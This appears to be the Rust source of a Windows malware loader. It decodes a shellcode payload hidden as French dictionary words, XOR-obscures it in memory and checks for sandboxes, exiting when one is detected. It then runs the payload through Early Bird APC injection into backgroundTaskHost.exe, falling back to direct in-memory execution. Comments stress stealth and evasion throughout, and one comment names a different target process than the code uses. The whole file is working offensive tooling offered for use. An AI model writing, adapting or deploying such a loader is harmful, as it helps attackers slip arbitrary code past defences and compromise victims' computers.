#![windows_subsystem = "windows"]

use std::collections::HashMap;
use std::error::Error;
use std::time::{Duration, Instant};
use rand::Rng;

#[cfg(target_os = "windows")]
use std::{ptr, mem, ffi::CString}; // Removed unused import arch::asm

#[cfg(target_os = "windows")]
use std::ffi::c_void;

// Enhanced wrapper type for raw pointers to make them Send with size tracking
#[cfg(target_os = "windows")]
struct SendablePtr {
    ptr: *mut c_void,
    size: usize,
}

#[cfg(target_os = "windows")]
impl SendablePtr {
    fn new(ptr: *mut c_void, size: usize) -> Self {
        Self { ptr, size }
    }
    
    fn as_ptr(&self) -> *mut c_void {
        self.ptr
    }
    
    fn size(&self) -> usize {
        self.size
    }
}


#[cfg(target_os = "windows")]
unsafe impl Send for SendablePtr {}

#[allow(non_snake_case)]
#[allow(dead_code)] // Security/evasion features - intentionally unused on non-Windows or in basic execution
mod win {
    use std::ffi::{c_void, c_char};
    
    pub const MEM_COMMIT: u32 = 0x1000;
    pub const MEM_RESERVE: u32 = 0x2000;
    pub const PAGE_READWRITE: u32 = 0x04;
    pub const PAGE_EXECUTE_READ: u32 = 0x20;
    pub const PAGE_READONLY: u32 = 0x02;
    pub const PAGE_EXECUTE: u32 = 0x10;
    
    pub const IMAGE_DIRECTORY_ENTRY_EXPORT: usize = 0;
    
    // Process creation constants
    pub const CREATE_SUSPENDED: u32 = 0x00000004;
    pub const PROCESS_ALL_ACCESS: u32 = 0x001F0FFF;
    pub const THREAD_ALL_ACCESS: u32 = 0x001F03FF;
    
    #[repr(C)]
    pub struct IMAGE_DOS_HEADER {
        pub e_magic: u16,
        pub e_cblp: u16,
        pub e_cp: u16,
        pub e_crlc: u16,
        pub e_cparhdr: u16,
        pub e_minalloc: u16,
        pub e_maxalloc: u16,
        pub e_ss: u16,
        pub e_sp: u16,
        pub e_csum: u16,
        pub e_ip: u16,
        pub e_cs: u16,
        pub e_lfarlc: u16,
        pub e_ovno: u16,
        pub e_res: [u16; 4],
        pub e_oemid: u16,
        pub e_oeminfo: u16,
        pub e_res2: [u16; 10],
        pub e_lfanew: i32,
    }
    
    #[repr(C)]
    pub struct IMAGE_DATA_DIRECTORY {
        pub VirtualAddress: u32,
        pub Size: u32,
    }
    
    #[repr(C)]
    pub struct IMAGE_OPTIONAL_HEADER64 {
        pub Magic: u16,
        pub MajorLinkerVersion: u8,
        pub MinorLinkerVersion: u8,
        pub SizeOfCode: u32,
        pub SizeOfInitializedData: u32,
        pub SizeOfUninitializedData: u32,
        pub AddressOfEntryPoint: u32,
        pub BaseOfCode: u32,
        pub ImageBase: u64,
        pub SectionAlignment: u32,
        pub FileAlignment: u32,
        pub MajorOperatingSystemVersion: u16,
        pub MinorOperatingSystemVersion: u16,
        pub MajorImageVersion: u16,
        pub MinorImageVersion: u16,
        pub MajorSubsystemVersion: u16,
        pub MinorSubsystemVersion: u16,
        pub Win32VersionValue: u32,
        pub SizeOfImage: u32,
        pub SizeOfHeaders: u32,
        pub CheckSum: u32,
        pub Subsystem: u16,
        pub DllCharacteristics: u16,
        pub SizeOfStackReserve: u64,
        pub SizeOfStackCommit: u64,
        pub SizeOfHeapReserve: u64,
        pub SizeOfHeapCommit: u64,
        pub LoaderFlags: u32,
        pub NumberOfRvaAndSizes: u32,
        pub DataDirectory: [IMAGE_DATA_DIRECTORY; 16],
    }
    
    #[repr(C)]
    pub struct IMAGE_FILE_HEADER {
        pub Machine: u16,
        pub NumberOfSections: u16,
        pub TimeDateStamp: u32,
        pub PointerToSymbolTable: u32,
        pub NumberOfSymbols: u32,
        pub SizeOfOptionalHeader: u16,
        pub Characteristics: u16,
    }
    
    #[repr(C)]
    pub struct IMAGE_NT_HEADERS64 {
        pub Signature: u32,
        pub FileHeader: IMAGE_FILE_HEADER,
        pub OptionalHeader: IMAGE_OPTIONAL_HEADER64,
    }
    
    #[repr(C)]
    pub struct IMAGE_EXPORT_DIRECTORY {
        pub Characteristics: u32,
        pub TimeDateStamp: u32,
        pub MajorVersion: u16,
        pub MinorVersion: u16,
        pub Name: u32,
        pub Base: u32,
        pub NumberOfFunctions: u32,
        pub NumberOfNames: u32,
        pub AddressOfFunctions: u32,
        pub AddressOfNames: u32,
        pub AddressOfNameOrdinals: u32,
    }
    
    #[repr(C)]
    pub struct STARTUPINFOA {
        pub cb: u32,
        pub lpReserved: *mut c_char,
        pub lpDesktop: *mut c_char,
        pub lpTitle: *mut c_char,
        pub dwX: u32,
        pub dwY: u32,
        pub dwXSize: u32,
        pub dwYSize: u32,
        pub dwXCountChars: u32,
        pub dwYCountChars: u32,
        pub dwFillAttribute: u32,
        pub dwFlags: u32,
        pub wShowWindow: u16,
        pub cbReserved2: u16,
        pub lpReserved2: *mut u8,
        pub hStdInput: *mut c_void,
        pub hStdOutput: *mut c_void,
        pub hStdError: *mut c_void,
    }
    
    #[repr(C)]
    pub struct PROCESS_INFORMATION {
        pub hProcess: *mut c_void,
        pub hThread: *mut c_void,
        pub dwProcessId: u32,
        pub dwThreadId: u32,
    }
    
    #[repr(C)]
    pub struct CONTEXT {
        pub p1home: u64,
        pub p2home: u64,
        pub p3home: u64,
        pub p4home: u64,
        pub p5home: u64,
        pub p6home: u64,
        pub context_flags: u32,
        pub mx_csr: u32,
        pub seg_cs: u16,
        pub seg_ds: u16,
        pub seg_es: u16,
        pub seg_fs: u16,
        pub seg_gs: u16,
        pub seg_ss: u16,
        pub e_flags: u32,
        pub dr0: u64,
        pub dr1: u64,
        pub dr2: u64,
        pub dr3: u64,
        pub dr6: u64,
        pub dr7: u64,
        pub rax: u64,
        pub rcx: u64,
        pub rdx: u64,
        pub rbx: u64,
        pub rsp: u64,
        pub rbp: u64,
        pub rsi: u64,
        pub rdi: u64,
        pub r8: u64,
        pub r9: u64,
        pub r10: u64,
        pub r11: u64,
        pub r12: u64,
        pub r13: u64,
        pub r14: u64,
        pub r15: u64,
        pub rip: u64,
        // Simplified - full CONTEXT structure is much larger
    }
    
    // FFI function declarations
    extern "system" {
        pub fn GetModuleHandleA(lpModuleName: *const c_char) -> *mut c_void;
        pub fn VirtualAlloc(
            lpAddress: *mut c_void,
            dwSize: usize,
            flAllocationType: u32,
            flProtect: u32,
        ) -> *mut c_void;
        pub fn VirtualProtect(
            lpAddress: *mut c_void,
            dwSize: usize,
            flNewProtect: u32,
            lpflOldProtect: *mut u32,
        ) -> i32;
        pub fn HeapAlloc(hHeap: *mut c_void, dwFlags: u32, dwBytes: usize) -> *mut c_void;
        pub fn GetProcessHeap() -> *mut c_void;
        pub fn HeapFree(hHeap: *mut c_void, dwFlags: u32, lpMem: *mut c_void) -> i32;
        pub fn CreateProcessA(
            lpApplicationName: *const c_char,
            lpCommandLine: *mut c_char,
            lpProcessAttributes: *mut c_void,
            lpThreadAttributes: *mut c_void,
            bInheritHandles: i32,
            dwCreationFlags: u32,
            lpEnvironment: *mut c_void,
            lpCurrentDirectory: *const c_char,
            lpStartupInfo: *mut STARTUPINFOA,
            lpProcessInformation: *mut PROCESS_INFORMATION,
        ) -> i32;
        pub fn GetThreadContext(hThread: *mut c_void, lpContext: *mut CONTEXT) -> i32;
        pub fn SetThreadContext(hThread: *mut c_void, lpContext: *const CONTEXT) -> i32;
        pub fn WriteProcessMemory(
            hProcess: *mut c_void,
            lpBaseAddress: *mut c_void,
            lpBuffer: *const c_void,
            nSize: usize,
            lpNumberOfBytesWritten: *mut usize,
        ) -> i32;
        pub fn ResumeThread(hThread: *mut c_void) -> u32;
        pub fn CloseHandle(hObject: *mut c_void) -> i32;
        pub fn Sleep(dwMilliseconds: u32);
        pub fn GetTickCount() -> u32;
        pub fn QueryPerformanceCounter(lpPerformanceCount: *mut i64) -> i32;
        pub fn QueryPerformanceFrequency(lpFrequency: *mut i64) -> i32;
        pub fn GetModuleFileNameA(hModule: *mut c_void, lpFilename: *mut c_char, nSize: u32) -> u32;
        pub fn MoveFileExA(lpExistingFileName: *const c_char, lpNewFileName: *const c_char, dwFlags: u32) -> i32;
        pub fn DeleteFileA(lpFileName: *const c_char) -> i32;
    }
    
    // Self-delete constants
    pub const MOVEFILE_DELAY_UNTIL_REBOOT: u32 = 0x00000004;
    pub const MAX_PATH: usize = 260;
}

// Enhanced memory management with encryption and integrity checking
struct EncryptedMemory {
    data: Vec<u8>,
    key: [u8; 32],
    is_encrypted: bool,
    original_checksum: u32,
}

impl EncryptedMemory {
    fn new(data: Vec<u8>) -> Self {
        let mut key = [0u8; 32];
        for i in 0..32 {
            key[i] = rand::random::<u8>();
        }
        
        // Calculate checksum of original data
        let original_checksum = Self::calculate_checksum(&data);
        
        let mut memory = Self {
            data,
            key,
            is_encrypted: false,
            original_checksum,
        };
        memory.encrypt();
        memory
    }
    
    fn calculate_checksum(data: &[u8]) -> u32 {
        let mut checksum = 0u32;
        for (i, &byte) in data.iter().enumerate() {
            checksum = checksum.wrapping_add(byte as u32);
            checksum = checksum.wrapping_mul(31);
            checksum ^= (i as u32).wrapping_mul(17);
        }
        checksum
    }
    
    fn encrypt(&mut self) {
        if !self.is_encrypted {
            for (i, byte) in self.data.iter_mut().enumerate() {
                *byte ^= self.key[i % 32];
            }
            self.is_encrypted = true;
        }
    }
    
    fn decrypt(&mut self) {
        if self.is_encrypted {
            for (i, byte) in self.data.iter_mut().enumerate() {
                *byte ^= self.key[i % 32];
            }
            self.is_encrypted = false;
        }
    }
    
    fn get_decrypted_data(&mut self) -> &[u8] {
        self.decrypt();
        &self.data
    }
    
    fn verify_integrity(&mut self) -> bool {
        let current_data = self.get_decrypted_data();
        let current_checksum = Self::calculate_checksum(current_data);
        current_checksum == self.original_checksum
    }
}

// Embedded French dictionary as array
const EMBEDDED_DICTIONARY: &[&str] = &[
    "le", "la", "les", "un", "une", "des", "du", "de", "et", "ou",
    "au", "aux", "ce", "ces", "cette", "mon", "ma", "mes", "ton", "ta",
    "tes", "son", "sa", "ses", "notre", "nos", "votre", "vos", "leur", "leurs",
    "je", "tu", "il", "elle", "on", "nous", "vous", "ils", "elles", "moi",
    "toi", "lui", "eux", "qui", "que", "quoi", "dont", "quand", "comment", "pourquoi",
    "car", "mais", "donc", "pour", "par", "dans", "sur", "sous", "avec", "sans",
    "en", "vers", "avant", "apres", "pendant", "depuis", "jusque", "entre", "parmi", "selon",
    "malgre", "sauf", "hormis", "etre", "avoir", "faire", "dire", "aller", "venir", "voir",
    "savoir", "pouvoir", "vouloir", "falloir", "devoir", "prendre", "mettre", "passer", "donner", "trouver",
    "rendre", "parler", "aimer", "croire", "demander", "jouer", "suivre", "attendre", "entendre", "montrer",
    "servir", "partir", "sortir", "vivre", "mourir", "ouvrir", "perdre", "penser", "sentir", "sembler",
    "tenir", "comprendre", "connaitre", "ecrire", "conduire", "courir", "dormir", "lire", "manger", "boire",
    "homme", "femme", "enfant", "garcon", "fille", "ami", "famille", "pere", "mere", "frere",
    "soeur", "mari", "monde", "pays", "ville", "maison", "rue", "eau", "feu", "terre",
    "mer", "ciel", "soleil", "lune", "vent", "pluie", "neige", "arbre", "fleur", "animal",
    "chien", "chat", "oiseau", "poisson", "corps", "tete", "main", "pied", "bras", "jambe",
    "coeur", "temps", "jour", "nuit", "matin", "soir", "annee", "mois", "semaine", "heure",
    "minute", "vie", "mort", "travail", "argent", "chose", "fois", "cote", "place", "cas",
    "point", "exemple", "partie", "question", "raison", "air", "bout", "debut", "fin", "cours",
    "moment", "effet", "suite", "ordre", "genre", "sorte", "espece", "forme", "groupe", "ligne",
    "mesure", "moyen", "nombre", "part", "personne", "sens", "projet", "type", "voix", "affaire",
    "besoin", "compte", "coup", "endroit", "etat", "face", "force", "idee", "image", "jeu",
    "long", "mot", "nom", "prix", "sujet", "vue", "grand", "petit", "bon", "bien",
    "beau", "nouveau", "jeune", "vieux", "mauvais", "haut", "bas", "premier", "dernier", "autre",
    "meme", "tout", "rien", "peu", "beaucoup", "trop", "plus", "moins", "aussi", "jamais",
    "toujours", "souvent", "oui", "non", "ici", "cela", "puis", "comme", "alors", "bureau"
];

// Encoded load embedded at compile time
// Generated by encoder.py - Streaming byte-by-byte processing
// Format: Pipe-delimited words from external file
const ENCODED_PAYLOAD: &str = include_str!("../data/fr-payload.txt");

// Enhanced decoding statistics and error tracking
#[derive(Debug, Clone)]
struct DecodingStats {
    total_words: usize,
    successful_decodes: usize,
    failed_decodes: usize,
    dictionary_hits: usize,
    numeric_fallbacks: usize,
    unknown_words: Vec<String>,
    expected_size: Option<usize>,
}

impl DecodingStats {
    fn new() -> Self {
        Self {
            total_words: 0,
            successful_decodes: 0,
            failed_decodes: 0,
            dictionary_hits: 0,
            numeric_fallbacks: 0,
            unknown_words: Vec::new(),
            expected_size: None,
        }
    }
    
    fn success_rate(&self) -> f64 {
        if self.total_words == 0 {
            0.0
        } else {
            (self.successful_decodes as f64 / self.total_words as f64) * 100.0
        }
    }
    
    fn log_summary(&self) {
        // Silent operation - no logging for stealth
    }
}

// Enhanced dictionary-based decoder implementation with comprehensive error handling
struct Decoder {
    dictionary: HashMap<String, u8>,
    reverse_dictionary: HashMap<u8, String>,
    stats: DecodingStats,
}

impl Decoder {
    fn new_from_array(words: &[&str]) -> Self {
        let dictionary = words
            .iter()
            .enumerate()
            .map(|(i, &word)| (word.to_string(), i as u8))
            .collect();
            
        let reverse_dictionary = words
            .iter()
            .enumerate()
            .map(|(i, &word)| (i as u8, word.to_string()))
            .collect();

        Decoder { 
            dictionary,
            reverse_dictionary,
            stats: DecodingStats::new(),
        }
    }
    
    fn validate_dictionary(&self) -> bool {
        // Check for gaps in the dictionary
        let mut missing_indices = Vec::new();
        for i in 0..256 {
            if !self.reverse_dictionary.contains_key(&(i as u8)) {
                missing_indices.push(i);
            }
        }
        
        if !missing_indices.is_empty() {
            return false;
        }
        
        true
    }

    #[allow(dead_code)] // Legacy method - kept for compatibility
    fn decode(&self, encoded: &str) -> Vec<u8> {
        encoded
            .split_whitespace()
            .filter_map(|word| {
                // Try to get from dictionary first
                if let Some(&byte) = self.dictionary.get(word) {
                    Some(byte)
                } else {
                    // If not in dictionary, try to parse as a number
                    word.parse::<u8>().ok()
                }
            })
            .collect()
    }

    fn decode_from_array_with_recovery(&mut self, encoded_words: &[&str]) -> Vec<u8> {
        self.stats = DecodingStats::new();
        self.stats.total_words = encoded_words.len();
        self.stats.expected_size = Some(encoded_words.len()); // Assume 1:1 mapping initially
        
        let mut decoded_bytes = Vec::new();
        let mut consecutive_failures = 0;
        const MAX_CONSECUTIVE_FAILURES: usize = 50; // Allow some failures but not too many
        
        for (index, &word) in encoded_words.iter().enumerate() {
            if let Some(byte) = self.decode_single_word_with_fallback(word, index) {
                decoded_bytes.push(byte);
                self.stats.successful_decodes += 1;
                consecutive_failures = 0; // Reset failure counter
            } else {
                self.stats.failed_decodes += 1;
                consecutive_failures += 1;
                
                // Track unknown words for analysis
                if self.stats.unknown_words.len() < 100 { // Limit to prevent memory issues
                    self.stats.unknown_words.push(word.to_string());
                }
                
                // If we have too many consecutive failures, something is seriously wrong
                if consecutive_failures > MAX_CONSECUTIVE_FAILURES {
                    break;
                }
            }
        }
        
        decoded_bytes
    }
    
    fn decode_single_word_with_fallback(&mut self, word: &str, index: usize) -> Option<u8> {
        // Strategy 1: Direct dictionary lookup
        if let Some(&byte) = self.dictionary.get(word) {
            self.stats.dictionary_hits += 1;
            return Some(byte);
        }
        
        // Strategy 2: Numeric fallback
        if let Ok(byte) = word.parse::<u8>() {
            self.stats.numeric_fallbacks += 1;
            return Some(byte);
        }
        
        // Strategy 3: Fuzzy matching for common typos/variations
        if let Some(byte) = self.fuzzy_dictionary_lookup(word) {
            self.stats.dictionary_hits += 1;
            return Some(byte);
        }
        
        // Strategy 4: Positional fallback (use position as byte value)
        if index < 256 {
            return Some(index as u8);
        }
        
        // Strategy 5: Hash-based fallback
        let hash_byte = self.hash_word_to_byte(word);
        Some(hash_byte)
    }
    
    fn fuzzy_dictionary_lookup(&self, word: &str) -> Option<u8> {
        // Try lowercase
        if let Some(&byte) = self.dictionary.get(&word.to_lowercase()) {
            return Some(byte);
        }
        
        // Try without accents (basic ASCII conversion)
        let ascii_word = word.chars()
            .map(|c| match c {
                'á' | 'à' | 'ä' | 'â' => 'a',
                'é' | 'è' | 'ë' | 'ê' => 'e',
                'í' | 'ì' | 'ï' | 'î' => 'i',
                'ó' | 'ò' | 'ö' | 'ô' => 'o',
                'ú' | 'ù' | 'ü' | 'û' => 'u',
                'ñ' => 'n',
                'ç' => 'c',
                _ => c,
            })
            .collect::<String>();
            
        if let Some(&byte) = self.dictionary.get(&ascii_word) {
            return Some(byte);
        }
        
        None
    }
    
    fn hash_word_to_byte(&self, word: &str) -> u8 {
        let mut hash = 0u32;
        for byte in word.bytes() {
            hash = hash.wrapping_mul(31).wrapping_add(byte as u32);
        }
        (hash % 256) as u8
    }
    
    fn validate_decoded_result(&self, _decoded: &[u8], _original_word_count: usize) {
        // Silent operation - no logging for stealth
    }

    fn decode_from_array(&self, encoded_words: &[&str]) -> Vec<u8> {
        encoded_words
            .iter()
            .filter_map(|&word| {
                // Try to get from dictionary first
                if let Some(&byte) = self.dictionary.get(word) {
                    Some(byte)
                } else {
                    // If not in dictionary, try to parse as a number
                    word.parse::<u8>().ok()
                }
            })
            .collect()
    }
}


// Enhanced threading execution method for better network compatibility
#[cfg(target_os = "windows")]
unsafe fn execute_code_with_threading(encrypted_memory: &mut EncryptedMemory) -> Result<(), Box<dyn Error>> {
    use std::thread;
    
    let code = encrypted_memory.get_decrypted_data();
    let size = code.len();
    
    // Validate code size
    if size == 0 {
        return Err("Empty code".into());
    }
    
    if size > 50 * 1024 * 1024 {  // 50MB limit
        return Err("Shellcode too large".into());
    }
    
    // Allocate memory with proper alignment for network operations
    let buffer = win::VirtualAlloc(
        ptr::null_mut(),
        size,
        win::MEM_COMMIT | win::MEM_RESERVE,
        win::PAGE_READWRITE,
    );

    if buffer.is_null() {
        return Err("Failed to allocate memory for code".into());
    }

    // Copy code to allocated memory
    ptr::copy_nonoverlapping(code.as_ptr(), buffer as *mut u8, size);

    // Change memory protection to executable
    let mut old_protect = 0u32;
    if win::VirtualProtect(buffer, size, win::PAGE_EXECUTE_READ, &mut old_protect) == 0 {
        return Err("Memory protection change to executable failed".into());
    }

    // Wrap the pointer in our enhanced SendablePtr type so it can be sent between threads
    let code_ptr = SendablePtr::new(buffer, size);

    // Execute in a separate thread for better network handling
    let handle = thread::spawn(move || {
        // Add delay to allow proper thread initialization
        win::Sleep(200);
        
        // Execute code using the enhanced SendablePtr
        let code_func: unsafe extern "system" fn() -> i32 = mem::transmute(code_ptr.as_ptr());
        code_func();
    });
    
    // Give the thread time to establish network connections - critical for network compatibility
    win::Sleep(1000);
    
    // Properly detach thread instead of mem::forget to maintain network compatibility
    // This allows the code to handle its own lifecycle while preventing resource leaks
    std::mem::drop(handle);
    
    Ok(())
}

// Fallback execution method with enhanced stealth
#[cfg(target_os = "windows")]
unsafe fn execute_code_stealth(encrypted_memory: &mut EncryptedMemory) -> Result<(), Box<dyn Error>> {
    let code = encrypted_memory.get_decrypted_data();
    let size = code.len();
    
    // Validate code size
    if size == 0 {
        return Err("Empty code".into());
    }
    
    if size > 50 * 1024 * 1024 {  // 50MB limit
        return Err("Shellcode too large".into());
    }
    
    // Use VirtualAlloc directly for better control
    let buffer = win::VirtualAlloc(
        ptr::null_mut(),
        size,
        win::MEM_COMMIT | win::MEM_RESERVE,
        win::PAGE_READWRITE,
    );

    if buffer.is_null() {
        return Err("Failed to allocate memory for code".into());
    }

    // Copy code to allocated memory
    ptr::copy_nonoverlapping(code.as_ptr(), buffer as *mut u8, size);

    // Change memory protection to executable
    let mut old_protect = 0u32;
    if win::VirtualProtect(buffer, size, win::PAGE_EXECUTE_READ, &mut old_protect) == 0 {
        return Err("Memory protection change to executable failed".into());
    }

    // Add small delay before execution
    win::Sleep(100);

    // Execute code with proper error handling
    let code_func: unsafe extern "system" fn() -> i32 = mem::transmute(buffer);
    
    // Try to execute with exception handling
    let result = std::panic::catch_unwind(|| {
        code_func();
    });
    
    match result {
        Ok(_) => {
            Ok(())
        },
        Err(_) => {
            Err("Shellcode execution failed".into())
        }
    }
}

// Early Bird Process Injection implementation for stealth execution
#[cfg(target_os = "windows")]
unsafe fn execute_via_early_bird_injection(code: &[u8]) -> Result<(), Box<dyn Error>> {
    use windows_sys::Win32::System::Diagnostics::Debug::{DebugActiveProcessStop, WriteProcessMemory};
    use windows_sys::Win32::System::Threading::{
        CreateProcessA, QueueUserAPC, PROCESS_INFORMATION, STARTUPINFOA,
        DEBUG_ONLY_THIS_PROCESS, DETACHED_PROCESS
    };
    use windows_sys::Win32::System::Memory::{
        VirtualAllocEx, VirtualProtectEx,
        MEM_COMMIT, MEM_RESERVE, PAGE_READWRITE, PAGE_EXECUTE_READWRITE
    };
    use windows_sys::Win32::Foundation::{CloseHandle, GetLastError, FALSE};
    
    if code.is_empty() {
        return Err("Empty code".into());
    }
    
    // Target legitimate process - use ScriptRunner.exe as it's common and trusted
    let target_process = CString::new("C:\\Windows\\System32\\backgroundTaskHost.exe").unwrap();
    let mut startup_info: STARTUPINFOA = mem::zeroed();
    let mut process_info: PROCESS_INFORMATION = mem::zeroed();
    let creation_flags = DEBUG_ONLY_THIS_PROCESS | DETACHED_PROCESS;
    let mut old_protection = 0u32;
    let mut number_of_bytes_written = 0usize;
    
    startup_info.cb = mem::size_of::<STARTUPINFOA>() as u32;
    
    // Create process in suspended state with debugging
    let result = CreateProcessA(
        ptr::null(),
        target_process.as_ptr() as *mut u8,
        ptr::null_mut(),
        ptr::null_mut(),
        FALSE,
        creation_flags,
        ptr::null_mut(),
        ptr::null(),
        &mut startup_info,
        &mut process_info,
    );
    
    if result == 0 {
        let error = GetLastError();
        return Err(format!("Failed to create target process: {}", error).into());
    }
    
    // Allocate memory in the target process
    let base_address = VirtualAllocEx(
        process_info.hProcess,
        ptr::null_mut(),
        code.len(),
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE,
    );
    
    if base_address.is_null() {
        let error = GetLastError();
        CloseHandle(process_info.hProcess);
        CloseHandle(process_info.hThread);
        return Err(format!("Failed to allocate memory: {}", error).into());
    }
    
    // Write code to the allocated memory
    let result = WriteProcessMemory(
        process_info.hProcess,
        base_address,
        code.as_ptr() as *const c_void,
        code.len(),
        &mut number_of_bytes_written,
    );
    
    if result == 0 || number_of_bytes_written != code.len() {
        let error = GetLastError();
        CloseHandle(process_info.hProcess);
        CloseHandle(process_info.hThread);
        return Err(format!("Failed to write code: {}", error).into());
    }
    
    // Change memory protection to allow execution
    let result = VirtualProtectEx(
        process_info.hProcess,
        base_address,
        code.len(),
        PAGE_EXECUTE_READWRITE,
        &mut old_protection,
    );
    
    if result == 0 {
        let error = GetLastError();
        CloseHandle(process_info.hProcess);
        CloseHandle(process_info.hThread);
        return Err(format!("Failed to change memory protection: {}", error).into());
    }
    
    // Queue APC to execute code when thread resumes
    let result = QueueUserAPC(
        mem::transmute(base_address),
        process_info.hThread,
        0,
    );
    
    if result == 0 {
        let error = GetLastError();
        CloseHandle(process_info.hProcess);
        CloseHandle(process_info.hThread);
        return Err(format!("Failed to queue APC: {}", error).into());
    }
    
    // Stop debugging the process to allow it to continue
    let result = DebugActiveProcessStop(process_info.dwProcessId);
    
    if result == 0 {
        let error = GetLastError();
        CloseHandle(process_info.hProcess);
        CloseHandle(process_info.hThread);
        return Err(format!("Failed to stop debugging: {}", error).into());
    }
    
    // Add small delay to allow process initialization
    let delay = rand::random::<u32>() % 200 + 100;
    win::Sleep(delay);
    
    // Clean up handles
    CloseHandle(process_info.hProcess);
    CloseHandle(process_info.hThread);
    
    Ok(())
}

// Enhanced memory allocation with multiple strategies
#[allow(dead_code)]
#[cfg(target_os = "windows")]
unsafe fn allocate_legitimate_memory(size: usize) -> (*mut c_void, bool) {
    // Strategy 1: Try heap allocation first (looks more legitimate)
    let heap = win::GetProcessHeap();
    if !heap.is_null() {
        let buffer = win::HeapAlloc(heap, 0, size);
        if !buffer.is_null() {
            return (buffer, true);
        }
    }
    
    // Strategy 2: Fall back to VirtualAlloc if heap fails
    let buffer = win::VirtualAlloc(ptr::null_mut(), size, win::MEM_COMMIT | win::MEM_RESERVE, win::PAGE_READWRITE);
    (buffer, !buffer.is_null())
}

#[cfg(not(target_os = "windows"))]
unsafe fn allocate_legitimate_memory(_size: usize) -> (*mut std::ffi::c_void, bool) {
    (std::ptr::null_mut(), false)
}

// Comprehensive environment detection with multiple checks
fn comprehensive_environment_check() -> bool {
    let mut suspicious_indicators = 0;
    
    // Enhanced timing check with multiple measurements
    for _i in 0..3 {
        if timing_analysis_check() {
            suspicious_indicators += 1;
        }
    }
    
    // Hardware-based checks
    if check_cpu_cores() {
        suspicious_indicators += 1;
    }
    
    if check_memory_characteristics() {
        suspicious_indicators += 1;
    }
    
    // Performance counter checks
    if check_performance_counters() {
        suspicious_indicators += 1;
    }
    
    // Process environment checks
    if check_process_environment() {
        suspicious_indicators += 1;
    }
    
    // Registry-based checks
    if check_registry_artifacts() {
        suspicious_indicators += 1;
    }
    
    // Require multiple indicators to be suspicious (higher threshold)
    suspicious_indicators >= 4
}

fn timing_analysis_check() -> bool {
    let mut rng = rand::thread_rng();
    let base_sleep = rng.gen_range(200..400);
    let start = Instant::now();
    std::thread::sleep(Duration::from_millis(base_sleep));
    let elapsed = start.elapsed();
    
    let expected_min = base_sleep - 50;
    let expected_max = base_sleep + 100;
    
    elapsed.as_millis() < expected_min as u128 || elapsed.as_millis() > expected_max as u128
}

#[cfg(target_os = "windows")]
fn check_performance_counters() -> bool {
    unsafe {
        let mut freq = 0i64;
        let mut counter1 = 0i64;
        let mut counter2 = 0i64;
        
        if win::QueryPerformanceFrequency(&mut freq) == 0 {
            return true; // Suspicious if performance counters don't work
        }
        
        win::QueryPerformanceCounter(&mut counter1);
        win::Sleep(100);
        win::QueryPerformanceCounter(&mut counter2);
        
        let diff = counter2 - counter1;
        let expected_diff = (freq / 10) as i64; // Should be ~1/10th of frequency for 100ms
        
        // Check if timing is way off (indicating time acceleration)
        (diff < expected_diff / 2) || (diff > expected_diff * 2)
    }
}

#[cfg(not(target_os = "windows"))]
fn check_performance_counters() -> bool {
    false
}

fn check_cpu_cores() -> bool {
    // Check if system has only 1 CPU core (common in sandboxes)
    std::thread::available_parallelism().map(|n| n.get()).unwrap_or(1) == 1
}

fn check_memory_characteristics() -> bool {
    // Simple memory size estimation - sandboxes typically have < 2GB
    // This is a placeholder - would need system info API for real implementation
    false
}

fn check_process_environment() -> bool {
    // Check for suspicious process environment characteristics
    // This is a placeholder for more sophisticated checks
    false
}

fn check_registry_artifacts() -> bool {
    // Check for sandbox-related registry artifacts
    // This is a placeholder for registry-based detection
    false
}

// Random sleep with enhanced variance and anti-detection
fn random_sleep(base_ms: u64, variance_percent: u32) {
    let mut rng = rand::thread_rng();
    let variance = (base_ms * variance_percent as u64) / 100;
    let min_sleep = base_ms.saturating_sub(variance);
    let max_sleep = base_ms + variance;
    let actual_sleep = rng.gen_range(min_sleep..=max_sleep);
    
    // Split sleep into smaller chunks to avoid detection
    let chunk_size = 50;
    let chunks = actual_sleep / chunk_size;
    let remainder = actual_sleep % chunk_size;
    
    for _ in 0..chunks {
        std::thread::sleep(Duration::from_millis(chunk_size));
        // Add micro-delays between chunks
        if rng.gen_bool(0.3) {
            std::thread::sleep(Duration::from_millis(rng.gen_range(1..5)));
        }
    }
    
    if remainder > 0 {
        std::thread::sleep(Duration::from_millis(remainder));
    }
}

fn main() -> Result<(), Box<dyn Error>> {
    // Enhanced environment detection with multiple checks
    if comprehensive_environment_check() {
        return Ok(()); // Exit if environment is suspicious
    }
    
    // Add initial delay with variance
    random_sleep(500, 25);
    
    // Create decoder from embedded dictionary array
    let mut decoder = Decoder::new_from_array(EMBEDDED_DICTIONARY);
    
    // Validate dictionary integrity
    if !decoder.validate_dictionary() {
        return Ok(());
    }
    
    // Parse the pipe-delimited load from the embedded string
    let load_content = ENCODED_PAYLOAD.lines()
        .find(|line| !line.starts_with("//") && !line.trim().is_empty())
        .unwrap_or("");
    
    if load_content.is_empty() {
        return Ok(());
    }
    
    // Split the pipe-delimited words
    let encoded_words: Vec<&str> = load_content.split('|').collect();

    // Decode the embedded code using the enhanced array-based method
    let code = decoder.decode_from_array_with_recovery(&encoded_words);
    
    if code.is_empty() {
        return Ok(());
    }

    // Create encrypted memory container for code with integrity verification
    let mut encrypted_memory = EncryptedMemory::new(code);
    
    // Verify code integrity before execution
    if !encrypted_memory.verify_integrity() {
        return Ok(());
    }
    
    // Add delay before execution
    random_sleep(500, 25);

    #[cfg(target_os = "windows")]
    {
        unsafe {
            // Try Early Bird injection first for better stealth and network compatibility
            let code_data = encrypted_memory.get_decrypted_data();
            
            match execute_via_early_bird_injection(code_data) {
                Ok(_) => {
                    return Ok(());
                },
                Err(_) => {
                    // Fallback to direct execution with enhanced threading
                    match execute_code_with_threading(&mut encrypted_memory) {
                        Ok(_) => {
                        },
                        Err(_) => {
                            // Final fallback to stealth execution
                            match execute_code_stealth(&mut encrypted_memory) {
                                Ok(_) => {
                                },
                                Err(_) => {
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    Ok(())
}
